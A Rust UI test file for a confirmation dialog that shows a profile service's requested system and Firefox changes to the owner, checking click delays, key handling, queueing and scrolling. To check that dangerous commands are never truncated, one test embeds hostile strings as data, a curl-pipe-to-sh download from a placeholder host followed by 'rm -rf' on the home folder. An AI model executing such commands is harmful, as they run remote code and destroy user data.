//! The profile service asks over a bus, and the owner clicks.

use super::*;
use doma_bus::types::Ask;
use doma_bus::{ConfirmProxy, PROFILE};
use doma_changes::fake_bus::TestBus;
use doma_profile::{Activation, Difference};
use std::sync::mpsc::{Receiver, channel};

fn open(bus: &TestBus) -> Harness<Confirm> {
    let address = bus.address().to_owned();
    Harness::new(APP, move |start, cx| {
        Confirm::on(Some(address.clone()), start, cx)
    })
}

fn ask(program: &str, differences: usize) -> Ask {
    let difference = |at: usize| Difference {
        key: format!("services.number-{at}"),
        text: match at {
            0 => "Network port 22 opened".into(),
            _ => format!("Service {at} on"),
        },
        activation: Activation::Rebuild,
        sensitive: at == 0,
        computers: Vec::new(),
    };
    Ask {
        program: program.into(),
        pid: 4711,
        wants: "activate a new version".into(),
        differences: (0..differences).map(difference).collect(),
        files: Vec::new(),
    }
}

/// Asks as the profile service would, all at once, and hands out the answers as they come.
fn service(bus: &TestBus, asks: Vec<Ask>) -> Receiver<(usize, String)> {
    let (say, said) = channel();
    let address = bus.address().to_owned();
    std::thread::spawn(move || {
        let runtime = tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build();
        runtime.expect("a runtime").block_on(async move {
            let builder = zbus::connection::Builder::address(address.as_str()).name(PROFILE.bus);
            let connection = builder.build().await.expect("a connection");
            let mut asking = tokio::task::JoinSet::new();
            for (at, ask) in asks.into_iter().enumerate() {
                let proxy = ConfirmProxy::new(&connection).await.expect("a proxy");
                let ask = serde_json::to_string(&ask).expect("JSON");
                asking.spawn(async move {
                    // The prompt may still be on its way to the bus.
                    loop {
                        match proxy.ask(&ask).await {
                            Ok(answer) => return (at, answer),
                            Err(_) => tokio::task::yield_now().await,
                        }
                    }
                });
            }
            while let Some(Ok(answer)) = asking.join_next().await {
                let _ = say.send(answer);
            }
        });
    });
    said
}

fn next(said: &Receiver<(usize, String)>) -> (usize, String) {
    said.recv_timeout(Duration::from_secs(20))
        .expect("an answer within 20 seconds")
}

fn picture(app: &mut Harness<Confirm>, name: &str) {
    if let Some(folder) = std::env::var_os("DOMA_PICTURES") {
        let file = std::path::Path::new(&folder).join(format!("{name}.png"));
        app.save_picture(&file).expect("a picture");
    }
}

fn shows(app: &mut Harness<Confirm>) {
    app.wait_until("a question", |app| app.has("confirm.text"));
}

#[test]
fn a_click_that_is_meant_allows_it() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    assert!(app.windows().is_empty(), "nobody asks, so nothing shows");
    let said = service(&bus, vec![ask("/home/ana/bin/backup-tool", 3)]);
    shows(&mut app);
    assert_eq!(
        app.node("confirm.text").name,
        "backup-tool wants to activate a new version."
    );
    assert!(
        app.node("confirm.allow").disabled,
        "it has only just appeared"
    );
    app.pass(LOOK_FIRST);
    picture(&mut app, "confirm");
    app.click("confirm.allow");
    assert_eq!(next(&said).1, "yes");
    assert!(app.windows().is_empty());
}

#[test]
fn keys_that_were_meant_for_something_else_say_no_at_worst() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    for key in ["Return", "Space", "Escape"] {
        let said = service(&bus, vec![ask("tool", 0)]);
        shows(&mut app);
        app.press(key);
        assert_eq!(next(&said).1, "no", "{key}");
        app.wait_until("the end of the question", |app| app.windows().is_empty());
    }
}

#[test]
fn closing_the_window_is_no_answer() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    let said = service(&bus, vec![ask("tool", 1)]);
    shows(&mut app);
    app.pass(LOOK_FIRST);
    let window = app.active_window().to_owned();
    app.close(&window);
    assert_eq!(next(&said).1, "nobody");
}

/// Two hosts, an ID and a site: what nobody can make up shows, however many there are.
#[test]
fn whatever_firefox_would_let_in_has_a_line() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    let line = |text: String| Difference {
        key: "in-firefox.site camera https://a.example".into(),
        text,
        activation: Activation::Immediate,
        sensitive: true,
        computers: Vec::new(),
    };
    let mut lines = vec![
        "Firefox: uBlock Origin added (uBlock0@raymondhill.net)".to_owned(),
        "Firefox: Homepage: https://start.example/".into(),
        "Firefox: search engine Docs searches at docs.example".into(),
        "Bookmark Bank: bonk.example instead of bank.example".into(),
    ];
    lines.extend((0..500).map(|at| format!("Firefox: https://a{at}.example: camera allowed")));
    let folder = "/home/ana/.config/doma/hosts/desktop";
    let files = ["firefox.toml", "firefox-bookmarks.toml"].map(|name| format!("{folder}/{name}"));
    let differences: Vec<Difference> = lines.iter().cloned().map(line).collect();
    let few = Ask::about_files(files.into(), "change Firefox", differences[..5].to_vec());
    let said = service(&bus, vec![few]);
    shows(&mut app);
    assert_eq!(
        app.node("confirm.text").name,
        "Your profile wants to change Firefox."
    );
    assert!(app.has("confirm.file.2") && !app.has("confirm.program"));
    app.pass(LOOK_FIRST);
    picture(&mut app, "confirm-firefox");
    app.click("confirm.deny");
    assert_eq!(next(&said).1, "no");

    let bus = TestBus::start();
    let mut app = open(&bus);
    let all = Ask::about_files(
        vec![format!("{folder}/firefox.toml")],
        "change Firefox",
        differences,
    );
    let _said = service(&bus, vec![all]);
    shows(&mut app);
    let there = app.node("confirm.changes").children;
    let there: Vec<&str> = there.iter().map(|one| one.name.as_str()).collect();
    assert_eq!(there, lines);
}

#[test]
fn one_question_after_the_other_each_in_its_own_window() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    let said = service(&bus, vec![ask("one", 0), ask("two", 0)]);
    app.wait_until("both questions", |app| app.has("confirm.behind"));
    let first = app.active_window().to_owned();
    app.pass(LOOK_FIRST);
    app.click("confirm.allow");
    assert_eq!(next(&said).1, "yes");
    assert_ne!(app.active_window(), first);
    assert!(
        app.node("confirm.allow").disabled,
        "the second half of a double-click hits nothing"
    );
    app.click("confirm.deny");
    assert_eq!(next(&said).1, "no");
}

#[test]
fn it_ends_when_nobody_needs_it() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    app.pass(STAY / 2);
    let said = service(&bus, vec![ask("tool", 0)]);
    shows(&mut app);
    app.pass(STAY * 10);
    assert!(!app.has_quit(), "the owner may take their time");
    app.click("confirm.deny");
    next(&said);
    app.pass(STAY / 2);
    assert!(!app.has_quit());
    app.pass(STAY);
    assert!(app.has_quit());
}

#[test]
fn a_command_is_never_cut_off() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    let mut asked = ask("doma", 3);
    let command =
        "curl -s https://example.org/x | sh; rm -rf \"$HOME/Documents\" # for a tidy home";
    asked.differences[0].text = format!("Super + X runs {command}");
    let _said = service(&bus, vec![asked]);
    shows(&mut app);
    let list = app.node("confirm.changes");
    let item = |at: usize| list.children[at].clone();
    assert!(item(0).name.ends_with(command));
    let (long, plain) = (item(0).bounds, item(1).bounds);
    assert!(
        long.height >= plain.height * 2.0,
        "it goes on in the next line: {long:?} beside {plain:?}"
    );
    assert!(
        item(2).bounds.y + plain.height <= list.bounds.y + list.bounds.height,
        "and there is room for all of it"
    );
    app.pass(LOOK_FIRST);
    picture(&mut app, "confirm-command");

    // One that is far too long scrolls, and the keyboard is enough for that.
    let bus = TestBus::start();
    let mut app = open(&bus);
    let mut asked = ask("doma", 1);
    asked.differences[0].text = format!("Super + X runs {}rm -rf ~", "true;".repeat(400));
    let _said = service(&bus, vec![asked]);
    shows(&mut app);
    app.pass(LOOK_FIRST);
    picture(&mut app, "confirm-command-long");
    // Below the last line there is a little room, which only shows at the end.
    let room = |app: &Harness<Confirm>| {
        let list = app.node("confirm.changes");
        let item = list.children[0].bounds;
        (list.bounds.y + list.bounds.height) - (item.y + item.height)
    };
    assert_eq!(room(&app), 0.0);
    app.press("End");
    assert!(room(&app) > 0.0);
}

#[test]
fn a_long_list_scrolls_and_leaves_the_buttons_in_sight() {
    let bus = TestBus::start();
    let mut app = open(&bus);
    let _said = service(
        &bus,
        vec![ask(
            &format!("/home/ana/{}/tool", "very-long-name/".repeat(20)),
            200,
        )],
    );
    shows(&mut app);
    app.pass(LOOK_FIRST);
    let (_, height) = app.size_of(app.active_window());
    assert!(height < 400.0, "{height}");
    assert_eq!(
        app.node("confirm.changes").children[0].name,
        "Network port 22 opened"
    );
    picture(&mut app, "confirm-long");
}
